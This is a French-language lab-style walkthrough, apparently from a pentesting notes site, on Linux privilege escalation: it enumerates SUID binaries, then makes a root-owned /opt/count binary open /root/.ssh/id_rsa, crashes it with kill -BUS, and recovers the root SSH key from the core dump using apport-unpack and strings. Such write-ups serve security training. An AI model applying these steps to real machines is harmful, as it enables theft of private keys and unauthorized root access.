---
icon: id-card
---

# SUID - dump mémoire (/opt/count) - Élévation de privilèges Linux

Avec la commande suivante, nous recherchons si notre utilisateur **a des privilèges** SUID :

```bash
find / -perm -4000 2>/dev/null
```

Nous trouvons un fichier rare situé à `/opt/count`, dont le propriétaire est `root`.

<figure><img src="../../.gitbook/assets/image (2319).png" alt=""><figcaption></figcaption></figure>

En exécutant ce binaire, il nous demande de fournir un fichier, puis il nous liste le nombre total de caractères, de mots et de lignes. Ce script va lire le contenu du fichier et ensuite afficher ses propriétés.

<figure><img src="../../.gitbook/assets/image (2320).png" alt="" width="563"><figcaption></figcaption></figure>

### Core Dump Binaire

En examinant le code source, nous pouvons observer qu'un core dump est généré, stockant temporairement le contenu en cas d'erreur.

<figure><img src="../../.gitbook/assets/image (2321).png" alt=""><figcaption></figcaption></figure>

Les erreurs sont enregistrées dans le répertoire `/var/crash`. Voici comment créer un core dump :

1.  **Entrer le nom du fichier ou du répertoire :**

    ```bash
    Enter source file/directory name: /root/.ssh/id_rsa
    ```

    _(Clé SSH root)_
2.  **Sauvegarder les résultats dans un fichier ?**

    ```css
    Save results to a file? [y/N]: ^Z
    ```

    _(Mettre en arrière-plan)_
3.  **Obtenir le PID :**

    ```bash
    ps
    ```

    _(Copier le PID)_
4.  **Tuer le processus :**

    ```bash
    kill -BUS 'PID'
    ```
5.  **Relancer le binaire :**

    ```bash
    fg
    ```
6.  **Vérifier le répertoire des core dumps :**

    ```bash
    ls -l /var/crash
    ```

    _(Un nouveau fichier apparaît : `_opt_count.1000.crash`)_

<figure><img src="../../.gitbook/assets/image (2322).png" alt=""><figcaption></figcaption></figure>

Nous avons maintenant un core dump en base64 contenant la clé SSH de root.

<figure><img src="../../.gitbook/assets/image (2323).png" alt=""><figcaption></figcaption></figure>

### Apport-umpack

Pour extraire les informations, nous allons utiliser `apport-unpack` :

```bash
apport-unpack /var/crash/_opt_count.1000.crash /tmp/ssh
```

Ensuite, nous allons lister le contenu du fichier dans `/tmp/ssh/coredump` à l'aide de `strings` :

<figure><img src="../../.gitbook/assets/image (2324).png" alt=""><figcaption></figcaption></figure>

Nous trouvons ainsi la clé SSH root

<figure><img src="../../.gitbook/assets/image (2325).png" alt=""><figcaption></figcaption></figure>
